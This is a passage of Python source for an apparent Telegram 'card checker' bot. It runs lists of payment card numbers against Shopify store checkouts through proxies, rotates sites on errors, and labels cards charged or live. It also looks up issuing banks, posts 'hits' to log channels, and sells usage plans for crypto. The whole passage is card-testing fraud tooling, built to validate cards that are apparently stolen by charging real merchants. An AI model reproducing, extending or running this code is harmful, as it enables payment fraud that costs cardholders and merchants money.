async def call_checker(cc: str, proxy: str, uid: int, retries: int = SITE_RETRY_ATTEMPTS) -> Dict[str, Any]:
    """Tries on different sites when SiteError / proxy error occurs."""
    last_res: Dict[str, Any] = {}
    used_sites: set = set()
    for attempt in range(retries):
        site = pick_site(uid, exclude=used_sites)
        if not site:
            if not last_res:
                return {"cls": "site_error", "response": "NO_SITE_CONFIGURED",
                        "amount": 0.0, "currency": "USD", "gateway": "Shopify",
                        "time_taken": 0.0, "retry": False, "receipt_url": "",
                        "_site": "", "_endpoint": pick_endpoint(), "raw": {}}
            break
        used_sites.add(site)
        endpoint = pick_endpoint()
        res = await _single_attempt(cc, proxy, endpoint, site)
        res["_site"] = site
        res["_endpoint"] = endpoint
        last_res = res

        if res["cls"] == "site_error" and attempt < retries - 1:
            newly, token = flag_site_for_review(site, res)
            if newly:
                asyncio.create_task(notify_site_review(site, res, token))
            await asyncio.sleep(0.4)
            continue
        if res["cls"] in ("proxy_error", "timeout") and attempt < retries - 1:
            await asyncio.sleep(0.5)
            continue
        return res
    return last_res or {"cls": "error", "response": "retries exhausted",
                        "amount": 0.0, "currency": "USD", "gateway": "Shopify",
                        "time_taken": 0.0, "retry": False, "receipt_url": "",
                        "_site": "", "_endpoint": pick_endpoint(), "raw": {}}

async def check_site_via_api(site: str, test_card: str, proxy: str = "") -> Dict[str, Any]:
    endpoint = pick_endpoint()
    return await _single_attempt(test_card, proxy, endpoint, site)

def determine_site_status(res: Dict[str, Any]) -> Dict[str, Any]:
    cls = res.get("cls", "error")
    amount = float(res.get("amount", 0) or 0)
    currency = res.get("currency", "USD")
    if cls == "site_error":
        return {"status": "dead", "price": 0.0, "currency": "USD"}
    elif cls in ("proxy_error", "timeout", "error", "rate_limited"):
        return {"status": "unknown", "price": 0.0, "currency": "USD"}
    else:
        return {"status": "live", "price": amount, "currency": currency}

def is_hit(cls): return cls in ("charged", "approved", "approved_nsf", "approved_ccn", "approved_3ds")

# ── UI & ANIMATION ───────────────────────────────────────────────────────────
SPIN = ["◐", "◓", "◑", "◒"]
def divider(): return "━━━━━━━━━━━━━━━━━━"

def _bar(pct, w=14):
    f = int(round(w * max(0, min(100, pct)) / 100))
    return "[" + "▰" * f + "▱" * (w - f) + "]"

def fmt_loading(cc, frame):
    return f"{pe('loading')} <b>{frame} Checking...</b>\n<blockquote><code>{esc(cc)}</code></blockquote>"

def fmt_start_frames(uid: int) -> List[str]:
    u = get_user(uid); plan_key = effective_plan(uid); plans = get_plans()
    p = plans.get(plan_key, plans["free"])
    first_name = (u["full_name"] if u and u["full_name"] else (u["username"] if u else "User")) or "User"
    plan_name = "ADMIN" if is_admin(uid) else p["name"]
    usage = f"{u['daily_checks'] if u else 0}/{p['limit']}" if not is_admin(uid) else "∞/∞"
    expiry = (u["expires_at"] if u and u["expires_at"] else "∞")
    header = f"<b>✧ 𝗫 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 ✧</b>\n\n"
    f1 = f"{header}<b>Hey, {esc(first_name)} !</b> {pe('smile')}"
    f2 = f"{f1}\n\n<b>Welcome to your premium workspace.</b>"
    f3 = (f"{f2}\n\n<b>╭─ 𝗔𝗖𝗖𝗢𝗨𝗡𝗧 𝗜𝗡𝗙𝗢</b>\n<b>│</b>\n<b>├ 𝗨𝗦𝗘𝗥 𝗜𝗗  :</b> <code>{uid}</code>")
    f4 = (f"{f3}\n<b>├ 𝗣𝗟𝗔𝗡     :</b> <b>{esc(plan_name)}</b>\n<b>├ 𝗨𝗦𝗔𝗚𝗘    :</b> <b>{esc(usage)}</b>\n<b>├ 𝗦𝗧𝗔𝗧𝗨𝗦   :</b> <b>ACTIVE</b> {pe('online') if 'online' in EMOJI else pe('check')}")
    f5 = f"{f4}\n<b>╰ 𝗘𝗫𝗣𝗜𝗥𝗬   :</b> <b>{esc(expiry)}</b>\n\n<b>⌁ 𝗫 𝗖𝗛𝗘𝗖𝗞𝗘𝗥  |  𝐃𝐞𝐯 {DEV_TAG}</b>"
    return [f1, f2, f3, f4, f5]

def _cls_label(cls: str) -> str:
    return {"charged": "CHARGED", "approved": "LIVE", "approved_nsf": "LIVE · NSF",
            "approved_ccn": "LIVE · CCN", "approved_3ds": "LIVE · 3DS",
            "declined": "DECLINED", "site_error": "SITE ERROR",
            "proxy_error": "PROXY ERROR", "timeout": "TIMEOUT",
            "error": "ERROR", "rate_limited": "RATE LIMITED"}.get(cls, cls.upper())

def _cls_icon(cls: str) -> str:
    if cls == "charged": return pe("approve1")
    if cls in ("approved", "approved_nsf", "approved_ccn", "approved_3ds"): return pe("approve2")
    if cls == "declined": return pe("decline1")
    return pe("error1")

def _fmt_amount(amt: float, cur: str) -> str:
    if amt and amt > 0: return f"<b>{amt:.2f} {esc(cur)}</b>"
    return "<b>—</b>"

def fmt_single(cc: str, res: Dict[str, Any]) -> str:
    cls = res.get("cls", "error")
    icon = _cls_icon(cls)
    num = cc.split("|")[0]; brand = card_brand(num)
    label = _cls_label(cls)
    amt = float(res.get("amount", 0) or 0); cur = res.get("currency", "USD")
    resp = esc(str(res.get("response", ""))[:140]) or "unknown"
    gate = esc(res.get("gateway", "Shopify") or "Shopify")
    tt = res.get("time_taken", 0) or 0
    try: tt = float(tt)
    except: tt = 0.0
    site = esc(res.get("_site", "") or "")
    receipt = str(res.get("receipt_url", "") or "").strip()

    lines = [
        f"{icon} <b>{label}</b>",
        divider(),
        f"{pe('diamond')} <b>BRAND</b> · <b>{esc(brand)}</b>",
        f"{pe('card')} <b>CC</b> · <code>{esc(cc)}</code>",
        f"{pe('check')} <b>Response</b> · <b>{resp}</b>",
        f"{pe('gem')} <b>Amount</b> · {_fmt_amount(amt, cur)}",
        f"{pe('bolt')} <b>Gate</b> · {gate}",
    ]
    if site: lines.append(f"{pe('globe')} <b>Site</b> · <code>{site}</code>")
    lines.append(f"{pe('clock')} <b>Time</b> · {tt:.2f}s")
    if receipt: lines.append(f"{pe('rocket')} <b>Receipt</b> · <a href='{esc(receipt)}'>View</a>")
    lines.append(divider())
    lines.append(f"{pe('user')} <b>DEV</b> · {DEV_TAG}")
    return "\n".join(lines)

def fmt_immediate_hit(cc: str, res: Dict[str, Any]) -> str:
    num = cc.split("|")[0]; brand = card_brand(num)
    amt = float(res.get("amount", 0) or 0); cur = res.get("currency", "USD")
    resp = esc(str(res.get("response", ""))[:200])
    gate = esc(res.get("gateway", "Shopify") or "Shopify")
    tt = res.get("time_taken", 0) or 0
    try: tt = float(tt)
    except: tt = 0.0
    site = esc(res.get("_site", "") or "")
    receipt = str(res.get("receipt_url", "") or "").strip()

    lines = [
        f"{pe('fire_hit')} <b>⚡ CHARGED HIT</b> <i>(mass)</i>",
        divider(),
        f"{pe('card')} <b>CC</b> · <code>{esc(cc)}</code>",
        f"{pe('diamond')} <b>Brand</b> · {esc(brand)}",
        f"{pe('check')} <b>Response</b> · <b>{resp}</b>",
        f"{pe('gem')} <b>Amount</b> · {_fmt_amount(amt, cur)}",
        f"{pe('bolt')} <b>Gate</b> · {gate}",
    ]
    if site: lines.append(f"{pe('globe')} <b>Site</b> · <code>{site}</code>")
    lines.append(f"{pe('clock')} <b>Time</b> · {tt:.2f}s")
    if receipt: lines.append(f"{pe('rocket')} <b>Receipt</b> · <a href='{esc(receipt)}'>View</a>")
    lines.append(divider())
    lines.append(f"{pe('user')} {DEV_TAG}")
    return "\n".join(lines)

def fmt_progress(done: int, total: int, counts: Dict[str, int], elapsed: float,
                 chunk_info: Optional[str] = None) -> str:
    pct = done * 100 / total if total else 0
    live = counts.get("approved",0) + counts.get("approved_nsf",0) + counts.get("approved_ccn",0) + counts.get("approved_3ds",0)
    err  = counts.get("error",0) + counts.get("timeout",0) + counts.get("proxy_error",0) + counts.get("site_error",0)
    speed = done / elapsed if elapsed > 0 else 0
    head = f"{pe('loading')} <b>𝐗 𝐂𝐇𝐂𝐊𝐄𝐑 · MASS</b>"
    if chunk_info: head += f"  <i>{esc(chunk_info)}</i>"
    return (
        f"{head}\n"
        f"<code>{done}/{total} · {pct:.0f}%</code>\n"
        f"<code>{_bar(pct)}</code>\n\n"
        f"{pe('approve1')} <b>CHARGED</b> {counts.get('charged',0)}   "
        f"{pe('approve2')} <b>LIVE</b> {live}\n"
        f"{pe('decline1')} <b>DECLINED</b> {counts.get('declined',0)}   "
        f"{pe('error1')} <b>ERR</b> {err}\n\n"
        f"{pe('bolt')} <b>SPEED</b> {speed:.1f} cc/s  ·  <b>TIME</b> {elapsed:.1f}s\n"
        f"{divider()}\n"
        f"{pe('user')} {DEV_TAG}"
    )

def fmt_summary(total, counts, elapsed, hits, skipped: int = 0):
    live = counts.get("approved",0) + counts.get("approved_nsf",0) + counts.get("approved_ccn",0) + counts.get("approved_3ds",0)
    err  = counts.get("error",0) + counts.get("timeout",0) + counts.get("proxy_error",0) + counts.get("site_error",0)
    lines = [
        f"{pe('check')} <b>COMPLETE</b>",
        divider(),
        f"{pe('box')} <b>TOTAL</b> · {total}" + (f"  <i>({skipped} skipped)</i>" if skipped else ""),
        f"{pe('clock')} <b>TIME</b> · {elapsed:.1f}s",
        f"{pe('approve1')} <b>CHARGED</b> · {counts.get('charged',0)}",
        f"{pe('approve2')} <b>LIVE</b> · {live}",
        f"{pe('decline1')} <b>DECLINED</b> · {counts.get('declined',0)}",
        f"{pe('error1')} <b>ERRORS</b> · {err}",
        f"{pe('gem')} <b>HITS</b> · {len(hits)}",
        divider(),
        f"{pe('user')} {DEV_TAG}",
    ]
    return "\n".join(lines)

def fmt_profile(uid: int) -> str:
    u = get_user(uid); plan_key = effective_plan(uid); plans = get_plans()
    p = plans.get(plan_key, plans["free"])
    uname = (u["username"] if u else "") or "N/A"
    full_name = (u["full_name"] if u else "") or uname
    expires = (u["expires_at"] if u else "") or "—"
    daily = u["daily_checks"] if u else 0
    return (
        f"{pe('user')} <b>{esc(full_name)}</b> <code>#{uid}</code>\n"
        f"{pe('tag')} <b>Handle</b> · @{esc(uname)}\n"
        f"{pe('lock')} <b>Access</b> · <b>{esc('ADMIN' if is_admin(uid) else p['name'])}</b>\n"
        f"{pe('clock')} <b>Expires</b> · {esc(expires)}\n"
        f"{divider()}\n"
        f"{pe('bolt')} <b>Daily</b> · {daily} / {p['limit']}\n"
        f"{pe('gem')} <b>Credits</b> · {u['credits'] if u else 0}\n"
        f"{divider()}\n"
        f"{pe('user')} {DEV_TAG}"
    )

def fmt_plans() -> str:
    plans = get_plans()
    lines = [f"{pe('gem')} <b>Plans & Pricing</b>", divider()]
    for key in ("free", "prem", "max", "unl"):
        p = plans.get(key)
        if not p: continue
        lines.append(f"{pe('diamond')} <b>{esc(p['name'])}</b> · {p['limit']} cards · batch {p['batch']}" +
                     (f" · ${p['price_usd']}" if p['price_usd'] else " · FREE"))
    lines.append(divider())
    lines.append(f"{pe('key')} <code>/redeem</code> KEY  ·  {pe('card')} /buy")
    lines.append(f"{pe('user')} {DEV_TAG} · Crypto Only")
    return "\n".join(lines)

def fmt_hit_card(cc, res, bin_info, username):
    cls = res.get("cls", "charged")
    num = cc.split("|")[0]; brand = card_brand(num)
    resp_msg = esc(str(res.get("response", ""))[:160]) or "unknown"
    amt = float(res.get("amount", 0) or 0); cur = res.get("currency", "USD")
    gate = esc(res.get("gateway", "Shopify") or "Shopify")
    tt = res.get("time_taken", 0) or 0
    try: tt = float(tt)
    except: tt = 0.0
    bank = esc(bin_info.get("bank", "N/A")) if bin_info else "N/A"
    country = esc(bin_info.get("country", "N/A")) if bin_info else "N/A"
    flag = bin_info.get("flag", "🌍") if bin_info else "🌍"
    ctype = esc(bin_info.get("type", "N/A")) if bin_info else "N/A"
    site = esc(res.get("_site", "") or "")
    receipt = str(res.get("receipt_url", "") or "").strip()

    lines = [
        f"{pe('approve1')} <b>{cls.upper()}</b>",
        divider(),
        f"{pe('diamond')} <b>BRAND</b> · {esc(brand)}",
        f"{pe('card')} <b>CC</b> · <code>{esc(cc)}</code>",
        f"{pe('check')} <b>Response</b> · <b>{resp_msg}</b>",
        f"{pe('gem')} <b>Amount</b> · {_fmt_amount(amt, cur)}",
        f"{pe('bolt')} <b>Gate</b> · {gate}",
    ]
    if site: lines.append(f"{pe('globe')} <b>Site</b> · <code>{site}</code>")
    lines.append(f"{pe('clock')} <b>Time</b> · {tt:.2f}s")
    if receipt: lines.append(f"{pe('rocket')} <b>Receipt</b> · <a href='{esc(receipt)}'>View</a>")
    lines.append(divider())
    lines.append(f"{pe('bank')} <b>Bank</b> · {bank}")
    lines.append(f"{flag} <b>Country</b> · {country}")
    lines.append(f"{pe('star')} <b>Type</b> · {ctype}")
    lines.append(divider())
    lines.append(f"{pe('user')} <b>user</b> · {esc(username)}")
    lines.append(f"{pe('user')} {DEV_TAG}")
    return "\n".join(lines)

def fmt_session_overview(uid: int, username: str, total: int, counts: Dict[str, int],
                         elapsed: float, all_results: List[Dict[str, Any]]) -> str:
    live = counts.get("approved",0) + counts.get("approved_nsf",0) + counts.get("approved_ccn",0) + counts.get("approved_3ds",0)
    err  = counts.get("error",0) + counts.get("timeout",0) + counts.get("proxy_error",0) + counts.get("site_error",0)
    hits = [r for r in all_results if is_hit(r.get("cls", ""))]

    out = []
    out.append("╔══════════════════════════════════════════════════════════════╗")
    out.append("║              ✧  X CHECKER — SESSION OVERVIEW  ✧             ║")
    out.append("╚══════════════════════════════════════════════════════════════╝")
    out.append("")
    out.append(f"User       : @{username or 'unknown'}  (id={uid})")
    out.append(f"Generated  : {datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M:%S')} UTC")
    out.append(f"Elapsed    : {elapsed:.2f}s")
    out.append(f"Total      : {total}")
    out.append("")
    out.append("────────────────────────── SUMMARY ──────────────────────────")
    out.append(f"  Charged   : {counts.get('charged',0)}")
    out.append(f"  Live      : {live}")
    out.append(f"  Declined  : {counts.get('declined',0)}")
    out.append(f"  Errors    : {err}")
    out.append(f"  Hits      : {len(hits)}")
    out.append("──────────────────────────────────────────────────────────────")
    out.append("")
    out.append(f"╭─ HITS ({len(hits)}) ─────────────────────────────────────────")
    for i, r in enumerate(hits, 1):
        cc = r.get("cc", "")
        cls = r.get("cls", "")
        resp = r.get("response", "")
        amt = float(r.get("amount", 0) or 0)
        cur = r.get("currency", "USD")
        gate = r.get("gateway", "")
        tt = r.get("time_taken", 0) or 0
        site = r.get("_site", "")
        receipt = r.get("receipt_url", "")
        raw = r.get("raw", {}) or {}
        try: raw_s = json.dumps(raw, ensure_ascii=False)[:500]
        except: raw_s = str(raw)[:500]
        out.append("")
        out.append(f"#{i}  [{cls.upper()}]")
        out.append(f"  CC        : {cc}")
        out.append(f"  Response  : {resp}")
        out.append(f"  Price     : {amt:.2f} {cur}" if amt > 0 else "  Price     : —")
        out.append(f"  Gateway   : {gate}")
        out.append(f"  Time      : {float(tt):.2f}s")
        out.append(f"  Site      : {site}")
        if receipt:
            out.append(f"  Receipt   : {receipt}")
        out.append(f"  Raw       : {raw_s}")
    if not hits:
        out.append("")
        out.append("  (no hits)")
    out.append("╰──────────────────────────────────────────────────────────────")
    out.append("")
    out.append(f"╭─ ALL CARDS ({len(all_results)}) ─────────────────────────────")
    for r in all_results:
        cc = r.get("cc", "")
        cls = r.get("cls", "")
        resp = str(r.get("response", ""))[:60].replace("\n", " ")
        amt = float(r.get("amount", 0) or 0)
        cur = r.get("currency", "USD")
        tt = r.get("time_taken", 0) or 0
        try: tt = float(tt)
        except: tt = 0.0
        site = r.get("_site", "")
        price_s = f"{amt:.2f} {cur}" if amt > 0 else "—"
        out.append(f"[{cls.upper():<13}] {cc} | {price_s:<14} | {resp:<60} | {tt:>6.2f}s | {site}")
    out.append("╰──────────────────────────────────────────────────────────────")
    out.append("")
    out.append(f"Generated by ✧ X CHECKER ✧  ·  Dev: @{OWNER_USERNAME}")
    return "\n".join(out)

# ══════════════════════════════════════════════════════════════════════════════
#  BOT / DISPATCHER INIT
# ══════════════════════════════════════════════════════════════════════════════
bot = Bot(BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()
router = Router()
dp.include_router(router)

_mass_tasks: Dict[int, asyncio.Event] = {}
_last_check_ts: Dict[int, float] = {}
_pending_state: Dict[int, Dict[str, Any]] = {}

def kb_cancel():
    return InlineKeyboardMarkup(
        inline_keyboard=[[pbtn("Cancel", icon="cross", color="danger", callback_data="cancel")]]
    )

def force_join_kb():
    with db() as c:
        rows = c.execute("SELECT title, invite_link FROM force_channels WHERE enabled=1 ORDER BY id").fetchall()
    btns = []
    for r in rows:
        if r["invite_link"]:
            btns.append([pbtn(f"Join {r['title'] or 'Channel'}", icon="send", color="primary", url=r["invite_link"])])
    btns.append([pbtn("Verify", icon="check", color="success", callback_data="verify_join")])
    return InlineKeyboardMarkup(inline_keyboard=btns)

def start_kb(uid: int):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Checker", icon="bolt", color="primary", callback_data="menu_checker"),
         pbtn("Plans", icon="crown", color="success", callback_data="menu_plans")],
        [pbtn("Profile", icon="user", color="primary", callback_data="menu_profile"),
         pbtn("BIN Lookup", icon="search", color="primary", callback_data="menu_bin")],
        [pbtn("Buy Plans", icon="card", color="success", callback_data="menu_buy"),
         pbtn("Contact", icon="send", color="success", url=DEV_LINK)],
        [pbtn("Feedback", icon="chat", color="primary", callback_data="menu_fb")],
    ])
    if is_admin(uid):
        kb.inline_keyboard.append([pbtn("Admin Panel", icon="shield", color="danger", callback_data="admin_panel")])
    return kb

def admin_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Sites", icon="globe", color="primary", callback_data="adm:sites"),
         pbtn("Add Site", icon="plus", color="success", callback_data="adm:addsite")],
        [pbtn("Check Sites", icon="search", color="primary", callback_data="adm:checksites"),
         pbtn("Remove Site", icon="cross", color="danger", callback_data="adm:delsite")],
        [pbtn("Review Sites", icon="warn", color="danger", callback_data="adm:reviewsites"),
         pbtn("Endpoints", icon="globe", color="primary", callback_data="adm:endpoints")],
        [pbtn("Channels", icon="send", color="primary", callback_data="adm:channels")],
        [pbtn("Settings", icon="warn", color="primary", callback_data="adm:settings")],
        [pbtn("Give Plan", icon="crown", color="success", callback_data="adm:giveplan"),
         pbtn("Give Credits", icon="gem", color="success", callback_data="adm:givecredit")],
        [pbtn("Broadcast", icon="send", color="danger", callback_data="adm:bc"),
         pbtn("Keygen", icon="key", color="success", callback_data="adm:keygen")],
        [pbtn("Ban/Unban", icon="ban", color="danger", callback_data="adm:ban"),
         pbtn("Total Users", icon="box", color="primary", callback_data="adm:users")],
        [pbtn("Admins", icon="shield", color="danger", callback_data="adm:admins"),
         pbtn("Logs", icon="box", color="primary", callback_data="adm:logs")],
        [pbtn("Maintenance", icon="warn", color="danger", callback_data="adm:maint"),
         pbtn("Lock Bot", icon="lock", color="danger", callback_data="adm:lock")],
    ])

def channels_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Force Join · Add", icon="plus", color="success", callback_data="adm:fj_add"),
         pbtn("Force Join · List", icon="box", color="primary", callback_data="adm:fj_list")],
        [pbtn("Force Join · Remove", icon="cross", color="danger", callback_data="adm:fj_del")],
        [pbtn("Hit Log Channel", icon="bolt", color="primary", callback_data="adm:hit")],
        [pbtn("Feedback Group", icon="send", color="primary", callback_data="adm:fb")],
        [pbtn("Notify Channel", icon="bell", color="primary", callback_data="adm:notify")],
        [pbtn("← Back", icon="cross", color="danger", callback_data="admin_panel")],
    ])

def settings_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Worker URL", icon="globe", color="primary", callback_data="adm:worker"),
         pbtn("Worker Key", icon="key", color="primary", callback_data="adm:workerkey")],
        [pbtn("Test Card", icon="card", color="success", callback_data="adm:testcard"),
         pbtn("Test Proxy", icon="globe", color="success", callback_data="adm:testproxy")],
        [pbtn("← Back", icon="cross", color="danger", callback_data="admin_panel")],
    ])

def endpoints_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Add Endpoints", icon="plus", color="success", callback_data="adm:ep_add"),
         pbtn("List Endpoints", icon="box", color="primary", callback_data="adm:ep_list")],
        [pbtn("Remove Endpoint", icon="cross", color="danger", callback_data="adm:ep_del")],
        [pbtn("← Back", icon="cross", color="danger", callback_data="admin_panel")],
    ])

def admin_text():
    with db() as c:
        fj_count = c.execute("SELECT COUNT(*) AS n FROM force_channels WHERE enabled=1").fetchone()["n"]
        pending_review = c.execute("SELECT COUNT(*) AS n FROM sites WHERE needs_review=1").fetchone()["n"]
    eps = get_endpoints()
    hit = get_setting("hit_log_channel", "") or "—"
    fb = get_setting("feedback_group", "") or "—"
    notify = get_setting("notify_channel", "") or "—"
    tc = get_setting("test_card", "") or "—"
    tp = get_setting("test_proxy", "") or "—"
    return (
        f"{pe('shield')} <b>Admin Panel</b>\n{divider()}\n"
        f"{pe('bolt')} <b>Status</b> · {'🔒 Locked' if get_setting('bot_locked','0')=='1' else '🟢 Active'}\n"
        f"{pe('warn')} <b>Maintenance</b> · {'ON' if get_setting('maintenance','0')=='1' else 'OFF'}\n"
        f"{pe('globe')} <b>Sites</b> · {len(get_sites())} live · {pending_review} for review\n"
        f"{pe('globe')} <b>Endpoints</b> · {len(eps)}\n"
        f"{pe('send')} <b>Force Join</b> · {fj_count} channel(s)\n"
        f"{pe('box')} <b>Hit Log</b> · <code>{esc(str(hit)[:30])}</code>\n"
        f"{pe('send')} <b>Feedback</b> · <code>{esc(str(fb)[:30])}</code>\n"
        f"{pe('bell')} <b>Notify</b> · <code>{esc(str(notify)[:30])}</code>\n"
        f"{pe('card')} <b>Test Card</b> · <code>{esc(str(tc)[:30])}</code>\n"
        f"{pe('globe')} <b>Test Proxy</b> · <code>{esc(str(tp)[:30])}</code>\n"
        f"{divider()}\n{pe('user')} {DEV_TAG}"
    )

async def check_force_sub(uid: int) -> bool:
    if is_admin(uid): return True
    with db() as c:
        chat_ids = [int(r["chat_id"]) for r in c.execute(
            "SELECT chat_id FROM force_channels WHERE enabled=1").fetchall()]
    if not chat_ids: return True
    for cid in chat_ids:
        try:
            m = await bot.get_chat_member(cid, uid)
            if m.status in ("left", "kicked"): return False
        except Exception: pass
    return True

async def notify_site_review(site: str, res: Dict[str, Any], token: str):
    """Notify owner + admins about a site that errored."""
    raw_s = ""
    try: raw_s = json.dumps(res.get("raw", {}) or {}, ensure_ascii=False)[:600]
    except: raw_s = str(res.get("raw", ""))[:600]
    text = (
        f"{pe('warn')} <b>Site Review Needed</b>\n"
        f"{divider()}\n"
        f"{pe('globe')} <b>Site</b> · <code>{esc(site)}</code>\n"
        f"{pe('error1')} <b>Class</b> · <code>{esc(res.get('cls',''))}</code>\n"
        f"{pe('check')} <b>Response</b> · {esc(str(res.get('response',''))[:200])}\n"
        f"{divider()}\n"
        f"<b>Raw:</b>\n<code>{esc(raw_s)}</code>"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        pbtn("✓ Keep", icon="check", color="success", callback_data=f"site_keep:{token}"),
        pbtn("✗ Delete", icon="cross", color="danger", callback_data=f"site_del:{token}"),
    ]])
    with db() as c:
        targets = set([OWNER_ID] + [r["uid"] for r in c.execute("SELECT uid FROM admins").fetchall()])
    for tid in targets:
        try: await bot.send_message(tid, text, reply_markup=kb)
        except Exception as e: log.debug(f"site review notify {tid}: {e}")

async def notify_hit(uid: int, username: str, cc: str, res: Dict[str, Any]):
    cls = res.get("cls", "")
    if not is_hit(cls): return
    bin_info = await lookup_bin(cc.split("|")[0][:6])
    hit_card = fmt_hit_card(cc, res, bin_info, username or str(uid))

    hl = get_setting("hit_log_channel", "")
    if hl:
        try:
            cid = int(hl) if str(hl).lstrip("-").isdigit() else hl
            await bot.send_message(cid, hit_card[:4000])
        except Exception as e: log.warning(f"hitlog: {e}")

    pub = get_setting("notify_channel", "")
    if pub:
        kind = "CHARGED" if cls == "charged" else "LIVE"
        amt = float(res.get("amount", 0) or 0)
        txt = (
            f"{pe('approve1')} <b>{kind} HIT</b>\n{divider()}\n"
            f"{pe('user')} <b>user</b> · {esc(username or str(uid))}\n"
            f"{pe('gem')} <b>amount</b> · <b>{amt:.2f} {esc(res.get('currency','USD'))}</b>\n"
            f"{pe('bolt')} <b>gate</b> · {esc(res.get('gateway','Shopify'))}\n"
            f"{pe('clock')} <b>time</b> · {datetime.now().strftime('%H:%M')}\n"
            f"{divider()}\n{pe('user')} {DEV_TAG}"
        )
        try:
            cid = int(pub) if str(pub).lstrip("-").isdigit() else pub
            await bot.send_message(cid, txt)
        except Exception as e: log.warning(f"pub: {e}")

# ══════════════════════════════════════════════════════════════════════════════
#  SINGLE + MASS CHECK
# ══════════════════════════════════════════════════════════════════════════════
async def do_single(msg: Message, cc: str, uid: int):
    u = get_user(uid)
    username = (u["username"] if u and u["username"] else "") or ""
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Join required channels first</b>", reply_markup=force_join_kb())

    proxies = get_live_proxies(uid)
    if not proxies and not is_admin(uid):
        kb = InlineKeyboardMarkup(
            inline_keyboard=[[pbtn("Add Proxy", icon="plus", color="success", callback_data="proxy_add")]]
        )
        return await msg.answer(
            f"{pe('error1')} <b>Access Denied · Proxy Required</b>\n"
            f"<blockquote>Add a live proxy first using /proxy or the button below.</blockquote>",
            reply_markup=kb,
        )

    # Cooldown BEFORE quota consumption (fix ordering bug)
    if not is_admin(uid):
        now = time.time()
        if now - _last_check_ts.get(uid, 0) < CARD_COOLDOWN_SEC:
            return await msg.answer(f"{pe('clock')} Cooldown {CARD_COOLDOWN_SEC:.1f}s")
        _last_check_ts[uid] = now
        ok, reason = consume_quota(uid, 1)
        if not ok:
            if reason == "banned": return await msg.answer(f"{pe('ban')} <b>You are banned</b>")
            return await msg.answer(f"{pe('error1')} <b>Daily limit reached</b>")

    m = await msg.answer(fmt_loading(cc, SPIN[0]))
    stop = asyncio.Event()

    async def anim():
        i = 0
        while not stop.is_set():
            try: await m.edit_text(fmt_loading(cc, SPIN[i % 4]))
            except Exception: pass
            i += 1
            try: await asyncio.wait_for(stop.wait(), timeout=0.8)
            except asyncio.TimeoutError: pass

    task = asyncio.create_task(anim())
    try:
        proxy = pick_proxy(uid, proxies)
        r = await call_checker(cc, proxy, uid)
    finally:
        stop.set()
        try: await asyncio.wait_for(task, timeout=2)
        except Exception:
            try: task.cancel()
            except Exception: pass

    with db() as c:
        c.execute(
            "INSERT INTO logs(uid,cc,cls,response,amount,currency,gateway,site,ts) VALUES (?,?,?,?,?,?,?,?,?)",
            (uid, cc, r.get("cls", ""), str(r.get("response", ""))[:200],
             float(r.get("amount", 0) or 0), r.get("currency", "USD"),
             r.get("gateway", "Shopify"), r.get("_site", ""), datetime.now(timezone.utc).isoformat()),
        )
        if is_hit(r.get("cls", "")):
            c.execute("UPDATE users SET total_hits=total_hits+1 WHERE uid=?", (uid,))

    await notify_hit(uid, username, cc, r)

    kb = InlineKeyboardMarkup(inline_keyboard=[[
        pbtn("Recheck", icon="rocket", color="primary", callback_data=f"rechk:{cc}"),
        pbtn("Save", icon="star", color="success", callback_data=f"save:{cc}")
    ]])
    text = fmt_single(cc, r)
    try: await m.delete()
    except Exception: pass
    await msg.answer(text, reply_markup=kb)

async def do_mass(msg: Message, cards: List[str], uid: int):
    u = get_user(uid)
    username = (u["username"] if u and u["username"] else "") or ""
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Join required channels first</b>", reply_markup=force_join_kb())

    proxies = get_live_proxies(uid)
    if not proxies and not is_admin(uid):
        kb = InlineKeyboardMarkup(
            inline_keyboard=[[pbtn("Add Proxy", icon="plus", color="success", callback_data="proxy_add")]]
        )
        return await msg.answer(
            f"{pe('error1')} <b>Access Denied · Proxy Required</b>\n"
            f"<blockquote>Add a live proxy first using /proxy or the button below.</blockquote>",
            reply_markup=kb,
        )

    # ── Auto-split by plan ──
    if is_admin(uid):
        batch_limit = 10**6
    else:
        plan = get_plans().get(effective_plan(uid), get_plans()["free"])
        batch_limit = plan["batch"]

    # Quota split
    skipped = 0
    if not is_admin(uid):
        remaining = quota_remaining(uid)
        if remaining <= 0:
            return await msg.answer(f"{pe('error1')} <b>Daily limit reached</b>")
        if len(cards) > remaining:
            skipped = len(cards) - remaining
            cards = cards[:remaining]
            await msg.answer(
                f"{pe('warn')} <b>Auto-split · daily limit</b>\n"
                f"<blockquote>Processing {len(cards)} / {len(cards)+skipped} cards. "
                f"{skipped} skipped (daily quota).</blockquote>"
            )
        ok, reason = consume_quota(uid, len(cards))
        if not ok:
            if reason == "banned": return await msg.answer(f"{pe('ban')} <b>You are banned</b>")
            return await msg.answer(f"{pe('error1')} <b>Quota error</b>")

    chunks = [cards[i:i+batch_limit] for i in range(0, len(cards), batch_limit)]
    total = len(cards)
    grand_start = time.time()
    cancel = asyncio.Event()
    _mass_tasks[msg.chat.id] = cancel

    # ── Preflight proxy check ──
    pre = await msg.answer(f"{pe('loading')} <b>Preflight · checking proxies…</b>")
    live_proxies, dead_cnt = await preflight_proxies(uid)
    if not live_proxies:
        if is_admin(uid):
            live_proxies = get_live_proxies(uid)
        if not live_proxies:
            try: await pre.delete()
            except: pass
            _mass_tasks.pop(msg.chat.id, None)
            return await msg.answer(f"{pe('error1')} <b>All proxies dead · add fresh ones</b>")
